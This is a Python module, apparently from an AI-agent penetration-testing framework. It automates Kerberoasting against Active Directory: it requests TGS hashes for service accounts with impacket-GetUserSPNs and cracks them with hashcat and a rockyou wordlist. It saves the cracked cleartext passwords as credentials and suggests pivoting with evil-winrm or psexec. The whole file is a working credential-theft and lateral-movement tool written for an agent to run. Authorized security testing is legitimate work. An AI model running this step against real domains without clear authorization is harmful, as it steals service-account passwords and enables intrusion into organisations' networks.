"""kerberoast_cascade — request + crack TGS hashes for SPN-enabled accounts.

Pipeline (in code, single cascade):
  1. impacket-GetUserSPNs <DOMAIN>/<USER>:<PASS> -dc-ip <IP> -request
     → enumerates accounts with SPNs + requests TGS for each, emits
       `$krb5tgs$` hashes (hashcat mode 13100).
  2. Parse the output for SPN principal names + their TGS hashes.
  3. Write each (account, hash) as a Credential with source="kerberoasted".
  4. Write a Finding listing the SPN-enabled accounts (CWE-309 — weak
     password mechanism allowing offline cracking of service accounts).
  5. If a wordlist is available in the sandbox, run `hashcat -m 13100`
     on the collected hashes and upgrade any cracked Credential from
     hash-only to {hash, password}.

Args:
  target    — DC IP address.
  domain    — AD domain FQDN (e.g. "acme.local").
  username  — authenticated AD user (any valid domain account).
  password  — that user's password (cleartext).
  wordlist  — optional path inside the sandbox; defaults to the bundled
              `/tmp/hellhound/wordlists/rockyou-mini.txt`.

The hashcat step is best-effort — `hashcat` may be missing or the
wordlist may not be uploaded yet. Either way the hashes are persisted
and the cascade returns the principal names so the operator can crack
offline if needed.
"""
import re
import shlex
from dataclasses import dataclass
from typing import Final

from hellhound.agent.engine_steps import register_step
from hellhound.agent.engine_steps._context import StepContext
from hellhound.agent.engine_steps._finding import EvidenceError, validate_finding
from hellhound.agent.engine_steps._result import StepResult
from hellhound.vault.schema import CommandEvidence, Credential, Finding

# Default wordlist seeded into the sandbox at engagement start; see
# Sandbox.upload_text in src/hellhound/sandbox/docker_sandbox.py.
_DEFAULT_WORDLIST: Final = "/tmp/hellhound/wordlists/rockyou-mini.txt"

# Hashcat output for cracked hashes follows: <hash>:<plaintext>
# Mode 13100 (TGS-Rep etype 23) produces hashes that start with
# "$krb5tgs$23$*<account>$<DOMAIN>$<SPN>*$<crypto>$<crypto>" — the
# colon-split below works because hashcat outputs <full-hash>:<plain>
# and the only colon in the hash itself is part of the SPN
# (e.g. mssql/host:1433). We anchor the parse on the trailing
# `$<32-hex>$<crypto>` shape via regex.
_TGS_HASH_RE = re.compile(r"^\$krb5tgs\$\d+\$\*([^*]+?)\*\$[0-9a-f]{32}\$[0-9a-f]+", re.IGNORECASE)
# Hashcat output is `<full-hash>:<plaintext>`. SPNs can contain a colon
# (e.g. `mssql/host:1433`) so a non-greedy match would split at the SPN
# colon, not the hashcat separator. Anchor on the trailing
# `$<hex>:<plaintext>` shape — the last crypto block is always hex.
_HASHCAT_CRACK_RE = re.compile(r"^(\$krb5tgs\$.+\$[0-9a-f]+):(.+)$")


@dataclass(frozen=True)
class _Roasted:
    """One harvested (account, hash) pair, optionally cracked."""
    account: str
    spn: str
    hash: str
    password: str | None = None  # filled in after hashcat


def _parse_getuserspns(stdout: str) -> list[_Roasted]:
    """Extract (account, SPN, hash) tuples from GetUserSPNs -request output.

    The hash line shape (etype 23 / RC4-HMAC) is:
        $krb5tgs$23$*<account>$<DOMAIN.COM>$<SPN>*$<16-byte-checksum-hex>$<crypto>

    The `*...*` block carries `account$DOMAIN$SPN` joined by `$`.
    """
    out: list[_Roasted] = []
    for raw in stdout.splitlines():
        line = raw.strip()
        if not line.startswith("$krb5tgs$"):
            continue
        m = _TGS_HASH_RE.match(line)
        if m is None:
            continue
        # Split *account$DOMAIN$SPN* on the inner `$` separators.
        # SPN may itself contain `/`, but never `$` (Kerberos forbids it).
        parts = m.group(1).split("$")
        if len(parts) < 3:
            continue
        account = parts[0]
        spn = "$".join(parts[2:])  # everything after the domain
        out.append(_Roasted(account=account, spn=spn, hash=line))
    return out


def _parse_hashcat_show(stdout: str) -> dict[str, str]:
    """Parse `hashcat --show` output into {hash: plaintext}."""
    cracked: dict[str, str] = {}
    for raw in stdout.splitlines():
        line = raw.strip()
        m = _HASHCAT_CRACK_RE.match(line)
        if m is None:
            continue
        cracked[m.group(1)] = m.group(2)
    return cracked


@register_step(
    name="kerberoast_cascade",
    description=(
        "Kerberoast — enumerate SPN-enabled AD accounts, request their "
        "TGS tickets, and try an offline crack with the bundled wordlist. "
        "Requires authenticated AD creds (any valid domain user). "
        "Args: target (DC IP), domain (FQDN), username, password, "
        "wordlist (optional)."
    ),
    input_schema={
        "type": "object",
        "properties": {
            "target":   {"type": "string", "description": "DC IP address"},
            "domain":   {"type": "string", "description": "AD domain FQDN"},
            "username": {"type": "string", "description": "Valid AD account"},
            "password": {"type": "string", "description": "Password for username"},
            "wordlist": {"type": "string", "description": "Optional wordlist path inside the sandbox"},
        },
        "required": ["target", "domain", "username", "password"],
    },
    default_timeout_s=300,
)
def step_kerberoast_cascade(ctx: StepContext) -> StepResult:
    target = str(ctx.args.get("target", "")).strip()
    domain = str(ctx.args.get("domain", "")).strip()
    user = str(ctx.args.get("username", "")).strip()
    pw = str(ctx.args.get("password", "")).strip()
    wordlist = str(ctx.args.get("wordlist") or _DEFAULT_WORDLIST).strip()
    if not target or not domain or not user or not pw:
        return StepResult(
            passed=False,
            message="target, domain, username, password all required",
        )

    # M1 — request TGS for every SPN-enabled account.
    request_cmd = (
        f"impacket-GetUserSPNs "
        f"{shlex.quote(domain)}/{shlex.quote(user)}:{shlex.quote(pw)} "
        f"-dc-ip {shlex.quote(target)} -request 2>&1"
    )
    request_out = ctx.exec(request_cmd, timeout=120).stdout or ""
    roasted = _parse_getuserspns(request_out)

    if not roasted:
        # Either the user has no SPN accounts in the domain, the creds
        # were wrong, or impacket failed to launch. Return diagnostically.
        return StepResult(
            passed=False,
            message=(
                "kerberoast: 0 TGS hashes harvested. "
                "Check creds, that the DC is reachable on port 88, and "
                "that impacket is installed in the sandbox."
            ),
            next_hint=(
                "Retry with a known-good account; if still empty, the "
                "domain has no SPN-enabled service accounts and Kerberoast "
                "is not a viable path here."
            ),
        )

    # M2 — best-effort hashcat crack against rockyou-mini.
    hashfile_path = "/tmp/hellhound/kerberoast.hashes"
    hashfile_seed = "\n".join(r.hash for r in roasted) + "\n"
    seed_cmd = (
        f"printf %s {shlex.quote(hashfile_seed)} > "
        f"{shlex.quote(hashfile_path)} && wc -l {shlex.quote(hashfile_path)}"
    )
    ctx.exec(seed_cmd, timeout=15)
    crack_cmd = (
        f"hashcat -m 13100 -a 0 --quiet --potfile-disable "
        f"{shlex.quote(hashfile_path)} {shlex.quote(wordlist)} "
        f"--runtime 60 2>&1 | tail -50"
    )
    crack_out = ctx.exec(crack_cmd, timeout=90).stdout or ""
    # `hashcat --show`-style format always emits HASH:PLAIN on cracked entries
    # even via the live output (after --runtime), parsed via the same regex.
    cracked = _parse_hashcat_show(crack_out)

    # M3 — persist credentials + a finding.
    enriched: list[_Roasted] = []
    for r in roasted:
        enriched.append(
            _Roasted(
                account=r.account, spn=r.spn, hash=r.hash,
                password=cracked.get(r.hash),
            )
        )

    finding_id = ctx.vault.next_finding_id()
    cracked_count = sum(1 for r in enriched if r.password)
    # Real, reproducible proof: the actual GetUserSPNs stdout that emitted the
    # `$krb5tgs$` TGS hashes. This is a Kerberos/AD result, not an HTTP probe —
    # CommandEvidence with the captured output is the only honest evidence here.
    # The password is redacted from the recorded command (never persist creds
    # cleartext) but the harvested hashes themselves are the verifiable artifact.
    proof_excerpt = (request_out.strip() or "<no GetUserSPNs output captured>")[:200]
    try:
        finding = validate_finding(Finding(
            id=finding_id,
            title=f"Kerberoast: {len(enriched)} SPN-enabled account(s) on {domain}",
            host=target, port=88,  # KDC
            cvss=8.1,
            cwe="CWE-309",  # Use of password-based authentication subject to offline crack
            cvss_vector="AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:L",
            status="confirmed",
            evidence=[CommandEvidence(
                cmd=(
                    f"impacket-GetUserSPNs {domain}/{user}:<pw-redacted> "
                    f"-dc-ip {target} -request"
                ),
                output_excerpt=proof_excerpt,
            )],
        ))
    except EvidenceError as exc:
        # The TGS hashes parsed but the captured output cannot back a confirmed
        # finding (e.g. empty stdout). Don't fabricate a confirmation.
        return StepResult(
            passed=False,
            message=(
                f"kerberoast: {len(enriched)} TGS hash(es) parsed but evidence "
                f"is insufficient to confirm ({exc}). Hashes not persisted as a "
                "confirmed finding."
            ),
            next_hint=(
                "Re-run GetUserSPNs and confirm the `$krb5tgs$` lines are present "
                "in stdout before treating this as a confirmed Kerberoast."
            ),
        )
    body_lines = [
        f"# {finding.title}",
        "",
        f"{len(enriched)} accounts with SPNs were Kerberoasted. "
        f"{cracked_count} cracked offline against the bundled wordlist.",
        "",
        "## Accounts",
        "",
    ]
    for r in enriched:
        flag = f" → **{r.password}**" if r.password else " (uncracked)"
        body_lines.append(f"- `{r.account}` (SPN: `{r.spn}`){flag}")
    body_lines.extend([
        "",
        "## Next steps",
        "",
        "- For uncracked hashes: run a bigger wordlist + rules offline.",
        "- For cracked accounts: pivot via `evil-winrm`, `psexec.py`, or "
        "the agent's `target_shell` tool.",
        "",
    ])
    ctx.vault.write_note(
        path=f"findings/{finding_id}-kerberoast-{domain.lower()}.md",
        model=finding,
        body="\n".join(body_lines),
    )

    # Persist each as a Credential — cracked ones with both hash + password.
    for r in enriched:
        cred = Credential(
            host=target, service="kerberos", port=88,
            username=f"{r.account}@{domain}",
            password=r.password,
            hash=r.hash,
            source="kerberoasted",
            verified=False,  # an offline crack hasn't been validated against the DC
        )
        slug = re.sub(r"[^a-z0-9]+", "-", r.account.lower()).strip("-")
        ctx.vault.write_note(
            path=f"creds/{slug}-kerberoasted.md",
            model=cred,
            body=(
                f"# Kerberoasted credential — {r.account}@{domain}\n\n"
                f"SPN: `{r.spn}`\n"
                + (f"Cleartext: `{r.password}`\n" if r.password else "Hash uncracked.\n")
                + f"\nHash:\n\n```\n{r.hash}\n```\n"
            ),
        )

    next_hint = (
        f"Try `evil-winrm -i {target} -u <account> -p '<cracked-pw>'` "
        f"for the cracked accounts."
        if cracked_count
        else f"Take the {len(enriched)} TGS hashes off-box for offline cracking "
        "with hashcat + a larger wordlist."
    )
    return StepResult(
        passed=True,
        finding_id=finding_id,
        message=f"{len(enriched)} accounts roasted, {cracked_count} cracked",
        next_hint=next_hint,
    )
